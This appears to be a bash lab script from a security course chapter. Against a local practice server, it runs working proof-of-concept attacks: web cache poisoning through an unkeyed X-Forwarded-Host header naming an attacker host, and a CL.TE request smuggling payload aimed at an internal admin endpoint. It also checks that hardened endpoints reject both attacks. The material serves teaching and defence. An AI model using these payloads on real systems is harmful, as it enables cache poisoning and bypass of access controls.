#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8632
BASE="http://127.0.0.1:${PORT}"
FAILURES=0

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 32 Request Attacks: Automated Exploit PoC"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/smuggle-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

echo ""
echo "=== 1. Exploiting Web Cache Poisoning on /v0/static/config.js ==="
curl -s -X POST "${BASE}/reset" >/dev/null
echo "Injecting unkeyed X-Forwarded-Host: evil-cdn.attacker.com into edge cache..."

# Poisoning request
curl -s -X GET "${BASE}/v0/static/config.js" -H "X-Forwarded-Host: evil-cdn.attacker.com" >/dev/null

echo "Victim requests clean URL (no headers)..."
RESP=$(curl -s -i -X GET "${BASE}/v0/static/config.js")
echo "${RESP}" | grep -i "x-cache"

FLAG=$(echo "${RESP}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if [ -n "$FLAG" ]; then
    echo ">> Exploit successful! Captured Poison Flag: ${FLAG}"
    VERIFY=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=poison" --data-urlencode "flag=${FLAG}")
    echo ">> Verification: ${VERIFY}"
    if ! echo "${VERIFY}" | grep -q '"solved":true'; then
        echo "Error: poison flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: poisoned cache did not serve the flag"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 2. Testing Cache Hardening on /v1/static/config.js ==="
echo "Attempting to poison /v1/static/config.js with X-Forwarded-Host..."
V1_RESP=$(curl -s -i -X GET "${BASE}/v1/static/config.js" -H "X-Forwarded-Host: evil-cdn.attacker.com")
echo "${V1_RESP}" | grep -i "vary" || true
if echo "${V1_RESP}" | grep -q "meridian.bank" && ! echo "${V1_RESP}" | grep -q "evil-cdn"; then
    echo ">> Defense verified: v1 ignored untrusted forwarded host and attached Vary: X-Forwarded-Host"
else
    echo "Error: v1 did not neutralize the unkeyed forwarded host"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 3. CL.TE Desync against /v0/smuggle (two-parser simulation) ==="
# Request #1 carries both framing headers; Content-Length covers a complete
# smuggled request. The front-end trusts Content-Length; Go's net/http backend
# honors Transfer-Encoding, drops Content-Length, and parses the smuggled
# request as one of its own. A victim request follows on the same connection.
SMUGGLED=$'GET /v1/admin/users HTTP/1.1\r\nHost: internal-admin\r\n\r\n'
BODY=$'0\r\n\r\n'"${SMUGGLED}"
STREAM="POST /v0/smuggle HTTP/1.1"$'\r\n'"Host: edge"$'\r\n'"Content-Length: ${#BODY}"$'\r\n'"Transfer-Encoding: chunked"$'\r\n\r\n'"${BODY}"$'GET /v0/intel HTTP/1.1\r\nHost: edge\r\n\r\n'

RESP3=$(curl -s -X POST --data-binary "${STREAM}" -H "Content-Type: text/plain" "${BASE}/v0/smuggle")
echo "Front-end vs backend view:"
echo "${RESP3}" | grep -o '"front_end_saw":\[[^]]*\]' | head -n 1
echo "${RESP3}" | grep -o '"backend_saw":\[[^]]*\]' | head -n 1

FLAG2=$(echo "${RESP3}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)
if echo "${RESP3}" | grep -q '"desync_exploited"' && [ -n "${FLAG2}" ]; then
    echo ">> Exploit successful! The backend parsed a request the front-end never saw. Captured Smuggle Flag: ${FLAG2}"
    VERIFY2=$(curl -s -G "${BASE}/verify" --data-urlencode "lab=smuggle" --data-urlencode "flag=${FLAG2}")
    echo ">> Verification: ${VERIFY2}"
    if ! echo "${VERIFY2}" | grep -q '"solved":true'; then
        echo "Error: smuggle flag verification failed"
        FAILURES=$((FAILURES+1))
    fi
else
    echo "Error: no front-end/backend disagreement detected: ${RESP3}"
    FAILURES=$((FAILURES+1))
fi

echo ""
echo "=== 4. Testing the Strict Edge on /v1/smuggle ==="
V1_SMUGGLE_CODE=$(curl -s -o /tmp/smuggle-v1-response.json -w "%{http_code}" -X POST --data-binary "${STREAM}" -H "Content-Type: text/plain" "${BASE}/v1/smuggle")
echo "HTTP status for ambiguous framing: ${V1_SMUGGLE_CODE} (expected 400)"

if [ "${V1_SMUGGLE_CODE}" -ne 400 ]; then
    echo "Error: the strict edge did not reject ambiguous framing"
    FAILURES=$((FAILURES+1))
elif ! grep -q "ambiguous framing rejected" /tmp/smuggle-v1-response.json; then
    echo "Error: rejection body did not explain the ambiguous framing refusal"
    FAILURES=$((FAILURES+1))
else
    echo ">> Defense verified: the edge refused to forward Content-Length + Transfer-Encoding together."
    echo "   (Go's net/http itself accepts this request and drops Content-Length — the refusal is the edge's job.)"
fi
rm -f /tmp/smuggle-v1-response.json

echo ""
if [ "${FAILURES}" -ne 0 ]; then
    echo "════════════════════════════════════════════════════════════════"
    echo " Chapter 32 checks FAILED: ${FAILURES} failure(s)."
    echo "════════════════════════════════════════════════════════════════"
    exit 1
fi

echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 32 request-level attack checks passed."
echo "════════════════════════════════════════════════════════════════"
exit 0
